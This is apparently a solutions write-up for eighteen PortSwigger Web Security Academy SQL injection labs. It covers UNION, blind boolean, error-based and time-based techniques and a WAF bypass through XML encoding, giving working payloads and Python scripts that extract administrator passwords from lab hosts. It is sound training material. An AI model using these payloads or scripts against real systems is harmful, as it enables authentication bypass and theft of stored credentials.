# SQL Injection - PortSwigger Web Security Academy

![SQL Injection](images/overview/sql-injection.png)

﷽

## Concept
## Concept

SQL injection lets you interfere with database queries by injecting input that gets concatenated into SQL strings without parameterization. The database executes what you meant as data as if it were part of the command.

Impact: authentication bypass, data retrieval, data modification, sometimes remote code execution. Prevention: parameterized queries (prepared statements), never concatenate user input into SQL, least-privilege database accounts.

---

<details>
<summary>1. SQL injection vulnerability in WHERE clause allowing retrieval of hidden data</summary>

**Screenshots:**

![Error single quote](images/01-retrieving-hidden-data/01-error-single-quote.png)
![Comment out rest](images/01-retrieving-hidden-data/02-comment-out-rest.png)
![OR 1=0 false condition](images/01-retrieving-hidden-data/03-or-1-0-false-condition.png)
![OR 1=1 all products](images/01-retrieving-hidden-data/04-or-1-1-all-products.png)
![Access](images/01-retrieving-hidden-data/access.png)
![Parameter Lifestyles](images/01-retrieving-hidden-data/parameter-Lifestyles.png)

Query: `SELECT * FROM products WHERE category = 'Gifts' AND released = 1`

**Payloads:**

```http
# Single quote → error
GET /filter?category=Gifts' HTTP/2

# Comment out rest → 200 OK
GET /filter?category=Gifts'-- HTTP/2

# Always true → show all products (including unreleased)
GET /filter?category=Gifts' OR 1=1-- HTTP/2
```

Root cause: Category parameter concatenated directly into WHERE clause.

</details>

---

<details>
<summary>2. SQL injection vulnerability allowing login bypass</summary>

**Screenshots:**

![Access](images/02-login-bypass/access.png)
![Error](images/02-login-bypass/error.png)
![Forward](images/02-login-bypass/forward.png)
![Go my account and login](images/02-login-bypass/go-my-account-and-login.png)
![My account get login administrator](images/02-login-bypass/my-account-get-login-administrator.png)
![Repeater](images/02-login-bypass/repeater.png)

Login query: `SELECT * FROM users WHERE username = '<input>' AND password = '<input>'`

**Payload:**

```http
POST /login HTTP/2
Content-Type: application/x-www-form-urlencoded

username=administrator'--&password=anything
```

Resulting query: `SELECT * FROM users WHERE username = 'administrator'--' AND password = '...'` — password check commented out.

Root cause: Username concatenated without sanitization.

</details>

---

<details>
<summary>3. SQL injection attack, querying the database type and version on Oracle</summary>

**Screenshots:**

![Open lab](images/03-db-version-oracle/open.png)
![Injection error](images/03-db-version-oracle/injection-error.png)
![Order by 1](images/03-db-version-oracle/order-by-1.png)
![Order by 2](images/03-db-version-oracle/order-by-2.png)
![Error order by 3](images/03-db-version-oracle/error-order-by-3.png)
![UNION NULL NULL](images/03-db-version-oracle/union-null-null.png)
![UNION strings](images/03-db-version-oracle/union-strings.png)
![UNION version](images/03-db-version-oracle/union-version.png)

**Payloads:**

```http
# Detect injection
GET /filter?category=Pets' HTTP/2           # 500 Internal Server Error

# Comment out the rest of the query
GET /filter?category=Pets'-- HTTP/2         # 200 OK

# Determine column count
GET /filter?category=Pets' ORDER BY 1--+ HTTP/2   # 200 OK
GET /filter?category=Pets' ORDER BY 2--+ HTTP/2   # 200 OK
GET /filter?category=Pets' ORDER BY 3--+ HTTP/2   # 500 Internal Server Error -> 2 columns

# Confirm UNION with NULLs (Oracle requires DUAL)
GET /filter?category=Pets' UNION SELECT NULL, NULL FROM dual--+ HTTP/2   # 200 OK

# Test string columns
GET /filter?category=Pets' UNION SELECT 'ABC', 'EFG' FROM dual--+ HTTP/2   # 200 OK

# Retrieve Oracle version banner
GET /filter?category=Pets' UNION SELECT BANNER, 'EFG' FROM v$version-- HTTP/2   # 200 OK
```

The final request returns the Oracle banner from `v$version`, including `CORE 11.2.0.2.0 Production`. Second column is a dummy string `'EFG'` to match the two-column UNION.

**Root cause:** The `category` parameter is concatenated directly into a SQL query without parameterization, allowing UNION-based SQL injection. Oracle syntax (`--`, `FROM DUAL`, `v$version`) comments out the original query, matches the two-column result, and reads the data dictionary view.

</details>

---

<details>
<summary>4. SQL injection attack, querying the database type and version on MySQL and Microsoft</summary>

**Screenshots:**

![Cheatsheet](images/04-db-version-mysql-microsoft/cheatsheet.png)
![Check version](images/04-db-version-mysql-microsoft/check-version.png)
![Error comment](images/04-db-version-mysql-microsoft/error-comment.png)
![Error order by 3](images/04-db-version-mysql-microsoft/error-order-by-3.png)
![Error](images/04-db-version-mysql-microsoft/error.png)
![Gift parameter](images/04-db-version-mysql-microsoft/gift-parameter.png)
![Give UNION SELECT NULL NULL](images/04-db-version-mysql-microsoft/give-union-select-null-null.png)
![HTTP history to repeater](images/04-db-version-mysql-microsoft/http-history-to-repeater.png)
![Input string vuln](images/04-db-version-mysql-microsoft/input-string-vuln.png)
![Open](images/04-db-version-mysql-microsoft/open.png)
![Order by 1](images/04-db-version-mysql-microsoft/order-by-1.png)
![Order by 2](images/04-db-version-mysql-microsoft/order-by-2.png)
![Success comment](images/04-db-version-mysql-microsoft/success-comment.png)

**Payloads:**

```http
# Detect injection
GET /filter?category=Gifts' HTTP/2          # 500 error
GET /filter?category=Gifts'-- HTTP/2        # 200 OK

# Column count
GET /filter?category=Gifts'+ORDER+BY+1-- HTTP/2   # 200
GET /filter?category=Gifts'+ORDER+BY+2-- HTTP/2   # 200
GET /filter?category=Gifts'+ORDER+BY+3-- HTTP/2   # 500 → 2 columns

# UNION with NULLs
GET /filter?category=Gifts'+UNION+SELECT+NULL,NULL-- HTTP/2

# Retrieve version (MySQL)
GET /filter?category=Gifts'+UNION+SELECT+@@version,NULL-- HTTP/2
# Result: 8.0.42-0ubuntu0.20.04.1
```

Root cause: Category filter vulnerable to UNION injection.

</details>

---

<details>
<summary>5. SQL injection attack, listing the database contents on non-Oracle databases</summary>

**Screenshots:**

![Error order by 3](images/05-db-contents-non-oracle/error-order-by-3.png)
![Find users tables](images/05-db-contents-non-oracle/find-users-tables.png)
![Open](images/05-db-contents-non-oracle/open.png)
![Params gift active proxy](images/05-db-contents-non-oracle/params-gift-active-proxy.png)
![Send repeater](images/05-db-contents-non-oracle/send-repeater.png)
![Success get credential administrator](images/05-db-contents-non-oracle/success-get-credential-administrator.png)
![Success get credential columns](images/05-db-contents-non-oracle/success-get-credential-columns.png)
![Success login credentials](images/05-db-contents-non-oracle/success-login-credentials.png)
![Test comment](images/05-db-contents-non-oracle/test-comment.png)
![Test error](images/05-db-contents-non-oracle/test-error.png)
![Test listing tables](images/05-db-contents-non-oracle/test-listing-tables.png)
![Test order by 1](images/05-db-contents-non-oracle/test-order-by-1.png)
![Test order by 2](images/05-db-contents-non-oracle/test-order-by-2.png)
![Test union null](images/05-db-contents-non-oracle/test-union-null.png)
![Test union string](images/05-db-contents-non-oracle/test-union-string.png)
![Verify credentials](images/05-db-contents-non-oracle/verify-credentials.png)

**Payloads:**

```http
# Column count: 2 columns (same as lab 4)

# String column test
GET /filter?category=Gifts'+UNION+SELECT+'A','B'-- HTTP/2

# List tables
GET /filter?category=Gifts'+UNION+SELECT+table_name,NULL+FROM+information_schema.tables-- HTTP/2
# Tables: users, pg_attribute, pg_rules, ...

# List columns of users table
GET /filter?category=Gifts'+UNION+SELECT+column_name,NULL+FROM+information_schema.columns+WHERE+table_name='users'-- HTTP/2
# Columns: username, password, ...

# Extract credentials
GET /filter?category=Gifts'+UNION+SELECT+username,password+FROM+users-- HTTP/2
# wiener / 4finpxteagdnnwxcu6bs
# administrator / <password>

# Login as administrator
```

Root cause: UNION injection + information_schema enumeration.

</details>

---

<details>
<summary>6. SQL injection attack, listing the database contents on Oracle</summary>

**Screenshots:**

![Open lab](images/06-db-contents-oracle/open.png)
![Injection error](images/06-db-contents-oracle/injection-error.png)
![Comment bypass](images/06-db-contents-oracle/comment-bypass.png)
![Order by 1](images/06-db-contents-oracle/order-by-1.png)
![Order by 2](images/06-db-contents-oracle/order-by-2.png)
![Error order by 3](images/06-db-contents-oracle/error-order-by-3.png)
![UNION strings](images/06-db-contents-oracle/union-strings.png)
![List tables](images/06-db-contents-oracle/list-tables.png)
![List columns](images/06-db-contents-oracle/list-columns.png)
![Credentials](images/06-db-contents-oracle/credentials.png)

**Payloads:**

```http
# Detect injection
GET /filter?category=Pets' HTTP/2           # 500 Internal Server Error

# Comment out the rest of the query
GET /filter?category=Pets'-- HTTP/2         # 200 OK

# Determine column count
GET /filter?category=Pets' ORDER BY 1-- HTTP/2   # 200 OK
GET /filter?category=Pets' ORDER BY 2-- HTTP/2   # 200 OK
GET /filter?category=Pets' ORDER BY 3-- HTTP/2   # 500 Internal Server Error -> 2 columns

# Confirm UNION with dummy strings (Oracle requires DUAL)
GET /filter?category=Pets' UNION SELECT 'alal','aaaa' FROM dual-- HTTP/2   # 200 OK

# List tables
GET /filter?category=Pets' UNION SELECT table_name,'AAAA' FROM all_tables-- HTTP/2   # 200 OK

# List columns of USERS_BTHBJS
GET /filter?category=Pets' UNION SELECT 'aaaa',column_name FROM all_tab_columns WHERE table_name='USERS_BTHBJS'-- HTTP/2   # 200 OK

# Extract credentials
GET /filter?category=Pets' UNION SELECT USERNAME_YKNXVE,PASSWORD_GPWZCD FROM USERS_BTHBJS-- HTTP/2   # 200 OK
```

Credentials found:

- administrator / 077xu82t35srpefizc21
- carlos / msyp2apb9kqw03fwqfwe
- wiener / lhrk8fgd7sna6oppd05q

**Root cause:** The `category` parameter is concatenated directly into a SQL query without parameterization, allowing UNION-based SQL injection. Oracle syntax (`--`, `FROM DUAL`, `all_tables`, `all_tab_columns`) enumerates the schema and dumps user credentials.

</details>

---

<details>
<summary>7. SQL injection UNION attack, determining the number of columns returned by the query</summary>

**Screenshots:**

![Access](images/07-union-column-count/access.png)
![Add + representation](images/07-union-column-count/add-+-repersentation.png)
![Change NULL](images/07-union-column-count/change-NULL.png)
![Comments](images/07-union-column-count/comments.png)
![Error in ORDER BY 4](images/07-union-column-count/Error-in-ORDER-BY-4.png)
![Error](images/07-union-column-count/error.png)
![Go to search parameter Pets](images/07-union-column-count/go-to-search-parameter-Pets.png)
![Intercept](images/07-union-column-count/intercept.png)
![ORDER BY 1](images/07-union-column-count/ORDER-BY-1.png)
![ORDER BY 2](images/07-union-column-count/ORDER-BY-2.png)
![ORDER BY 3](images/07-union-column-count/ORDER-BY-3.png)
![ORDER BY give detected select table in 3](images/07-union-column-count/ORDER-BY-give-a-detected-select-table-in-3.png)
![Success](images/07-union-column-count/success.png)

**Payloads:**

```http
GET /filter?category='ORDER+BY+1-- HTTP/2   # 200
GET /filter?category='ORDER+BY+2-- HTTP/2   # 200
GET /filter?category='ORDER+BY+3-- HTTP/2   # 200
GET /filter?category='ORDER+BY+4-- HTTP/2   # 500 → 3 columns

# Verify with UNION
GET /filter?category='UNION+SELECT+1,2,3-- HTTP/2   # 500
GET /filter?category='UNION+SELECT+NULL,NULL,NULL-- HTTP/2   # 200 OK
```

Root cause: ORDER BY determines column count; UNION SELECT NULL verifies.

</details>

---

<details>
<summary>8. SQL injection UNION attack, finding a column containing text</summary>

**Screenshots:**

![Access](images/08-union-text-column/access.png)
![Change NULL](images/08-union-text-column/change-NULL.png)
![Comments](images/08-union-text-column/comments.png)
![Error in ORDER BY 4](images/08-union-text-column/Error-in-ORDER-BY-4.png)
![Error](images/08-union-text-column/error.png)
![Intercept and repeater](images/08-union-text-column/intercept-and-repeater.png)
![Open Gifts parameter](images/08-union-text-column/Open-Gifts-parameter.png)
![ORDER BY 1](images/08-union-text-column/ORDER-BY-1.png)
![ORDER BY 2](images/08-union-text-column/ORDER-BY-2.png)
![ORDER BY 3](images/08-union-text-column/ORDER-BY-3.png)
![Response success](images/08-union-text-column/response-success.png)

**Payloads:**

```http
# 3 columns (from lab 7)

# Test each column for string type
GET /filter?category=Gifts'+UNION+SELECT+'A',NULL,NULL-- HTTP/2
GET /filter?category=Gifts'+UNION+SELECT+NULL,'A',NULL-- HTTP/2
GET /filter?category=Gifts'+UNION+SELECT+NULL,NULL,'A'-- HTTP/2

# Column accepting string identified
# Lab goal: retrieve string 'uoAwik'
GET /filter?category=Gifts'+UNION+SELECT+'uoAwik',NULL,NULL-- HTTP/2
```

Root cause: String column identified via UNION SELECT with test strings.

</details>

---

<details>
<summary>9. SQL injection UNION attack, retrieving data from other tables</summary>

**Screenshots:**

![Access](images/09-union-retrieve-data/access.png)
![Change NULL](images/09-union-retrieve-data/change-NULL.png)
![Change tables input string](images/09-union-retrieve-data/change-tables-input-string.png)
![Comments](images/09-union-retrieve-data/comments.png)
![Copy paste URL](images/09-union-retrieve-data/copy-paste-url.png)
![Error in ORDER BY 3](images/09-union-retrieve-data/error-in-ORDER-BY-3.png)
![Error](images/09-union-retrieve-data/error.png)
![Intercept and repeater](images/09-union-retrieve-data/intercept-and-repeater.png)
![Leak](images/09-union-retrieve-data/leak.png)
![Login](images/09-union-retrieve-data/login.png)
![Open Gifts parameter](images/09-union-retrieve-data/Open-Gifts-parameter.png)
![Open response](images/09-union-retrieve-data/open-respone.png)
![ORDER BY 1](images/09-union-retrieve-data/ORDER-BY-1.png)
![ORDER BY 2](images/09-union-retrieve-data/ORDER-BY-2.png)
![Statements username password](images/09-union-retrieve-data/statments-username-password.png)
![Success login](images/09-union-retrieve-data/success-login.png)

**Payloads:**

```http
# Column count: 3

# Retrieve usernames and passwords from users table
GET /filter?category=Gifts'+UNION+SELECT+username,password,NULL+FROM+users-- HTTP/2

# Results: wiener / 4finpxteagdnnwxcu6bs, administrator / <password>

# Login as administrator
```

Root cause: UNION injection retrieves data from other tables.

</details>

---

<details>
<summary>10. SQL injection UNION attack, retrieving multiple values in a single column</summary>

**Screenshots:**

![Access](images/10-union-multiple-values/access.png)
![Comments](images/10-union-multiple-values/comments.png)
![Error change tables input string](images/10-union-multiple-values/error-change-tables-input-string.png)
![Error in ORDER BY 3](images/10-union-multiple-values/error-in-ORDER-BY-3.png)
![Error input | string concatenation](images/10-union-multiple-values/error-input-|-string-concatenation.png)
![Error input ||| string concatenation](images/10-union-multiple-values/error-input-|||-string-concatenation.png)
![Error input |||| string concatenation](images/10-union-multiple-values/error-input-||||-string-concatenation.png)
![Error](images/10-union-multiple-values/error.png)
![Intercept and repeater](images/10-union-multiple-values/intercept-and-repeater.png)
![Login](images/10-union-multiple-values/login.png)
![Open Pets parameter](images/10-union-multiple-values/Open-Pets-parameter.png)
![Opsgrep string concatenation references](images/10-union-multiple-values/opsgrep-string-concatenation-references.png)
![ORDER BY 1](images/10-union-multiple-values/ORDER-BY-1.png)
![ORDER BY 2](images/10-union-multiple-values/ORDER-BY-2.png)
![PortSwigger string concatenation reference](images/10-union-multiple-values/portswigger-string-concatenation-reference.png)
![Success change tables input null](images/10-union-multiple-values/success-change-tables-input-null.png)
![Success change tables input string b](images/10-union-multiple-values/success-change-tables-input-string-b.png)
![Success login](images/10-union-multiple-values/success-login.png)
![Success spawn users password input ||''|| string concatenation](images/10-union-multiple-values/success-spawn-users-password-input-||''||-string-concatenation.png)
![Success spawn users password input ||'+'|| string concatenation](images/10-union-multiple-values/success-spawn-users-password-input-||'+'||-string-concatenation.png)
![Success spawn users password input ||'_'|| string concatenation](images/10-union-multiple-values/success-spawn-users-password-input-||'_'||-string-concatenation.png)
![Success spawn users password input ||'~'|| string concatenation](images/10-union-multiple-values/success-spawn-users-password-input-||'~'||-string-concatenation.png)
![Success spawn users password input || string concatenation](images/10-union-multiple-values/success-spawn-users-password-input-||-string-concatenation.png)
![Union select statements error](images/10-union-multiple-values/union-select-statments-error.png)

**Payloads:**

```http
# Column count: 2 (second column accepts strings)

# String concatenation (varies by DB)
# PostgreSQL / Oracle / MySQL:
GET /filter?category=Pets'+UNION+SELECT+NULL,username||' '||password+FROM+users-- HTTP/2

# SQL Server:
GET /filter?category=Pets'+UNION+SELECT+NULL,username+'+'+' '+password+FROM+users-- HTTP/2

# Tested operators:
# || (PostgreSQL, Oracle, MySQL with PIPES_AS_CONCAT)
# + (SQL Server)
# CONCAT() function
# CONCAT_WS(', ', username, password)
```

Root cause: Single string column forces concatenation of multiple values.

</details>

---

<details>
<summary>11. Blind SQL injection with conditional responses</summary>

**Screenshots:**

![Go my login](images/11-blind-conditional-responses/go-my-login.png)
![Login administrator](images/11-blind-conditional-responses/login-administrator.png)
![Open](images/11-blind-conditional-responses/open.png)
![Python script](images/11-blind-conditional-responses/python-script.png)
![Run python script](images/11-blind-conditional-responses/run-python-script.png)
![Send repeater](images/11-blind-conditional-responses/send-repeater.png)
![Test comment](images/11-blind-conditional-responses/test-comment.png)
![Test length gt 15](images/11-blind-conditional-responses/test-length-gt-15.png)
![Test length gt 19](images/11-blind-conditional-responses/test-length-gt-19.png)
![Test length gt 1](images/11-blind-conditional-responses/test-length-gt-1.png)
![Test length gt 20](images/11-blind-conditional-responses/test-length-gt-20.png)
![Test request normal](images/11-blind-conditional-responses/test-request-normal.png)
![Test single quote welcome back](images/11-blind-conditional-responses/test-single-quote-welcome-back.png)
![Test substring progress](images/11-blind-conditional-responses/test-substring-progress.png)
![Verify users table](images/11-blind-conditional-responses/verify-users-table.png)

Vulnerable parameter: `TrackingId` cookie. True condition → "Welcome back" message.

**Payloads:**

```http
# Confirm injection
Cookie: TrackingId=test'-- 

# Verify users table
Cookie: TrackingId=test' AND (SELECT 'a' FROM users LIMIT 1)='a'-- 

# Password length (boolean-based)
Cookie: TrackingId=test' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>1)='a'-- 
Cookie: TrackingId=test' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>15)='a'-- 
Cookie: TrackingId=test' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>19)='a'-- 
Cookie: TrackingId=test' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>20)='a'-- 

# Character extraction (SUBSTRING)
Cookie: TrackingId=test' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a'-- 
```

**Python automation:**

```python
import requests, string

url = "https://<target>.web-security-academy.net/login"
tracking_id = "<tracking_id>"
session = "<session>"
chars = string.ascii_lowercase + string.digits
password = ""

for pos in range(1, 31):
    for char in chars:
        cookies = {
            "TrackingId": f"{tracking_id}' AND (SELECT SUBSTRING(password,{pos},1) FROM users WHERE username='administrator')='{char}'--",
            "session": session
        }
        r = requests.get(url, cookies=cookies)
        if "Welcome back!" in r.text:
            password += char
            print(f"[+] {pos}: {char} -> {password}")
            break

print(f"Password: {password}")
```

Root cause: Boolean-based blind SQLi via `TrackingId` cookie; response differs on condition.

</details>

---

<details>
<summary>12. Blind SQL injection with conditional errors</summary>

**Screenshots:**

![01 access](images/12-blind-conditional-errors/01-access.png)
![02 open pages](images/12-blind-conditional-errors/02-open-pages.png)
![03 activate proxy](images/12-blind-conditional-errors/03-activate-proxy.png)
![04 send request to repeater](images/12-blind-conditional-errors/04-send-request-to-repeater.png)
![05 test single quote](images/12-blind-conditional-errors/05-test-single-quote.png)
![06 test sql comment](images/12-blind-conditional-errors/06-test-sql-comment.png)
![07 test true condition](images/12-blind-conditional-errors/07-test-true-condition.png)
![08 test false condition](images/12-blind-conditional-errors/08-test-false-condition.png)
![09 password length greater than 1](images/12-blind-conditional-errors/09-password-length-greater-than-1.png)
![10 password length greater than 100](images/12-blind-conditional-errors/10-password-length-greater-than-100.png)
![11 password length result](images/12-blind-conditional-errors/11-password-length-result.png)
![12 password length enumeration script](images/12-blind-conditional-errors/12-password-length-enumeration-script.png)
![13 test substring password](images/12-blind-conditional-errors/13-test-substring-password.png)
![14 password character enumeration script](images/12-blind-conditional-errors/14-password-character-enumeration-script.png)
![15 administrator password extracted](images/12-blind-conditional-errors/15-administrator-password-extracted.png)
![16 administrator login](images/12-blind-conditional-errors/16-administrator-login.png)
![17 login success](images/12-blind-conditional-errors/17-login-success.png)

Vulnerable: `TrackingId` cookie. True condition → HTTP 500 (error), False → HTTP 200.

**Payloads:**

```http
# True condition → error (division by zero)
Cookie: TrackingId=...' AND (SELECT CASE WHEN 1=1 THEN 1/0 ELSE 'a' END)='a'-- 

# False condition → no error
Cookie: TrackingId=...' AND (SELECT CASE WHEN 1=2 THEN 1/0 ELSE 'a' END)='a'-- 

# Password length
Cookie: TrackingId=...' AND (SELECT CASE WHEN LENGTH(password) > {len} THEN 1/0 ELSE 'a' END FROM users WHERE username='administrator')='a'-- 

# Character extraction
Cookie: TrackingId=...' AND (SELECT CASE WHEN SUBSTR(password,{pos},1)='{char}' THEN 1/0 ELSE 'a' END FROM users WHERE username='administrator')='a'-- 
```

**Python automation:**

```python
import requests, string

url = "https://<target>.web-security-academy.net/"
tracking_id = "<tracking_id>"
session = "<session>"
chars = string.ascii_letters + string.digits
password = ""

# Length
for length in range(1, 31):
    cookies = {
        "TrackingId": f"{tracking_id}' AND (SELECT CASE WHEN LENGTH(password) > {length} THEN 1/0 ELSE 'a' END FROM users WHERE username='administrator')='a'--",
        "session": session
    }
    if requests.get(url, cookies=cookies).status_code == 500:
        print(f"[+] Length > {length}")
    else:
        print(f"[+] Password length: {length}")
        break

# Characters
for pos in range(1, length+1):
    for char in chars:
        cookies = {
            "TrackingId": f"{tracking_id}' AND (SELECT CASE WHEN SUBSTR(password,{pos},1)='{char}' THEN 1/0 ELSE 'a' END FROM users WHERE username='administrator')='a'--",
            "session": session
        }
        if requests.get(url, cookies=cookies).status_code == 500:
            password += char
            print(f"[+] {pos}: {char} -> {password}")
            break

print(f"Password: {password}")
```

Root cause: Conditional errors (division by zero) reveal boolean state via HTTP status.

</details>

---

<details>
<summary>13. Visible error-based SQL injection</summary>

**Screenshots:**

![01 access](images/13-visible-error-based/01-access.png)
![02 send to repeater](images/13-visible-error-based/02-send-to-repeater.png)
![03 single quote](images/13-visible-error-based/03-single-quote.png)
![04 sql comments](images/13-visible-error-based/04-sql-comments.png)
![05 cast integer false](images/13-visible-error-based/05-cast-integer-false.png)
![06 cast integer true](images/13-visible-error-based/06-cast-integer-true.png)
![07 extract username](images/13-visible-error-based/07-extract-username.png)
![08 limit one username](images/13-visible-error-based/08-limit-one-username.png)
![09 extract password](images/13-visible-error-based/09-extract-password.png)
![10 clear cookie retry](images/13-visible-error-based/10-clear-cookie-retry.png)
![11 administrator login](images/13-visible-error-based/11-administrator-login.png)
![12 completed](images/13-visible-error-based/12-completed.png)

Vulnerable: `TrackingId` cookie. Errors displayed in response.

**Payloads:**

```http
# Trigger error
Cookie: TrackingId=...' 

# Extract via CAST error
Cookie: TrackingId=...' AND CAST((SELECT username FROM users LIMIT 1) AS int)=0-- 

# Extract password
Cookie: TrackingId=...' AND CAST((SELECT password FROM users LIMIT 1) AS int)=0-- 

# Error message reveals: "invalid input syntax for integer: 'administrator'"
```

Root cause: Database error messages include injected query results.

</details>

---

<details>
<summary>14. Blind SQL injection with time delays</summary>

**Screenshots:**

![Access](images/14-blind-time-delays/access.png)
![Administrator login page](images/14-blind-time-delays/administrator-login-page.png)
![Capture request repeater](images/14-blind-time-delays/capture-request-repeater.png)
![Identify users table](images/14-blind-time-delays/identify-users-table.png)
![Test false condition](images/14-blind-time-delays/test-false-condition.png)
![Test true condition](images/14-blind-time-delays/test-true-condition.png)
![Test pg sleep time delay](images/14-blind-time-delays/test-pg-sleep-time-delay.png)
![Verify administrator username](images/14-blind-time-delays/verify-administrator-username.png)

Vulnerable: `TrackingId` cookie. Time-based blind (PostgreSQL `pg_sleep`).

**Payloads:**

```http
# Time delay functions
# Oracle: dbms_pipe.receive_message(('a'),10)
# Microsoft: WAITFOR DELAY '0:0:10'
# PostgreSQL: pg_sleep(10)

# Test condition
Cookie: TrackingId=...' || (SELECT CASE WHEN 1=1 THEN pg_sleep(10) ELSE 0 END)-- 

# Verify users table + admin user
Cookie: TrackingId=...' || (SELECT CASE WHEN (SELECT username FROM users LIMIT 1)='administrator' THEN pg_sleep(10) ELSE 0 END)-- 
```

Root cause: `pg_sleep()` in conditional CASE statement causes measurable delay when true.

</details>

---

<details>
<summary>15. Blind SQL injection with time delays and information retrieval</summary>

**Screenshots:**

![Test password length 1](images/15-blind-time-delays-info-retrieval/test-password-length-1.png)
![Test password length 10](images/15-blind-time-delays-info-retrieval/test-password-length-10.png)
![Confirm password length 20](images/15-blind-time-delays-info-retrieval/confirm-password-length-20.png)
![Test password character](images/15-blind-time-delays-info-retrieval/test-password-character.png)
![Extract password python](images/15-blind-time-delays-info-retrieval/extract-password-python.png)
![Verify zeroday username](images/15-blind-time-delays-info-retrieval/verify-zeroday-username.png)

Password length: 20 chars. Time-based character enumeration.

**Python automation:**

```python
import requests, string, time

url = "https://<target>.web-security-academy.net/"
tracking_id = "<tracking_id>"
session = "<session>"
delay, threshold = 10, 9.5
chars = string.ascii_lowercase + string.digits
password = ""

http = requests.Session()
http.headers["User-Agent"] = "Mozilla/5.0"

for pos in range(1, 21):  # length is 20
    for char in chars:
        cookies = {
            "TrackingId": f"{tracking_id}'||(SELECT CASE WHEN SUBSTRING(password,{pos},1)='{char}' THEN pg_sleep({delay}) ELSE pg_sleep(0) END FROM users WHERE username='administrator')--",
            "session": session
        }
        start = time.perf_counter()
        try:
            http.get(url, cookies=cookies, timeout=delay + 10)
            elapsed = time.perf_counter() - start
            if elapsed >= threshold:
                password += char
                print(f"[+] {pos:02}: {char} | {elapsed*1000:.2f} ms")
                break
        except requests.RequestException:
            continue
    else:
        print(f"\n[!] Stopped at position {pos}")
        break

print(f"\n[+] Password: {password}")
```

Root cause: Time-based blind SQLi via `pg_sleep()` in `TrackingId` cookie; character-by-character extraction.

</details>

---

<details>
<summary>16. Blind SQL injection with out-of-band interaction</summary>

**Screenshots:**

*No screenshots available yet for this section, maybe next time*

</details>

---

<details>
<summary>17. Blind SQL injection with out-of-band data exfiltration</summary>

**Screenshots:**

*No screenshots available yet for this section, maybe next time*

</details>

---

<details>
<summary>18. SQL injection with filter bypass via XML encoding</summary>

**Screenshots:**

![Administrator login](images/18-xml-filter-bypass/administrator-login.png)
![Capture XML request repeater](images/18-xml-filter-bypass/capture-xml-request-repeater.png)
![Extract usernames passwords](images/18-xml-filter-bypass/extract-usernames-passwords.png)
![Hex entities encoding](images/18-xml-filter-bypass/hex-entities-encoding.png)
![Information schema table enumeration](images/18-xml-filter-bypass/information-schema-table-enumeration.png)
![Open](images/18-xml-filter-bypass/open.png)
![Order by 1 column test](images/18-xml-filter-bypass/order-by-1-column-test.png)
![Order by 2 column error](images/18-xml-filter-bypass/order-by-2-column-error.png)
![SQL injection WAF blocked](images/18-xml-filter-bypass/sql-injection-waf-blocked.png)
![Time based sqli test](images/18-xml-filter-bypass/time-based-sqli-test.png)
![Union select null test](images/18-xml-filter-bypass/union-select-null-test.png)
![Users table column enumeration](images/18-xml-filter-bypass/users-table-column-enumeration.png)
![Users table discovery](images/18-xml-filter-bypass/users-table-discovery.png)

Endpoint: `POST /product/stock` with XML. WAF blocks SQL keywords → use XML hex entities.

**Payloads:**

```xml
<!-- Column count -->
<!-- ORDER BY 1 → 200 OK -->
<!-- ORDER BY 2 → error → 1 column -->
<stockcheck>
<productid><hex_entities>1 ORDER BY 1--</hex_entities></productid>
<storeid>1</storeid>
</stockcheck>

<!-- UNION SELECT -->
<!-- UNION SELECT NULL → 200 OK -->
<stockcheck>
<productid><hex_entities>1 UNION SELECT NULL--</hex_entities></productid>
<storeid>1</storeid>
</stockcheck>

<!-- Table enumeration -->
<!-- UNION SELECT table_name FROM information_schema.tables -->
<stockcheck>
<productid><hex_entities>1 UNION SELECT table_name FROM information_schema.tables--</hex_entities></productid>
<storeid>1</storeid>
</stockcheck>

<!-- Column enumeration -->
<!-- UNION SELECT column_name FROM information_schema.columns WHERE table_name='users' -->
<stockcheck>
<productid><hex_entities>1 UNION SELECT column_name FROM information_schema.columns WHERE table_name='users'--</hex_entities></productid>
<storeid>1</storeid>
</stockcheck>

<!-- Extract credentials -->
<!-- UNION SELECT username || '~' || password FROM users -->
<stockcheck>
<productid><hex_entities>1 UNION SELECT username || '~' || password FROM users--</hex_entities></productid>
<storeid>1</storeid>
</stockcheck>
```

Tag `<hex_entities>...</hex_entities>` (Burp Hackvertor) encodes **every character** inside it into XML hex entities (`&#xHH;`) before the request is sent. The XML parser then decodes the entities before the WAF inspects them, so SQL keywords like `SELECT`, `NULL`, `FROM`, `WHERE`, and table/column names bypass the filter.

Root cause: XML parser decodes hex entities before WAF inspection, bypassing SQL keyword filters.

</details>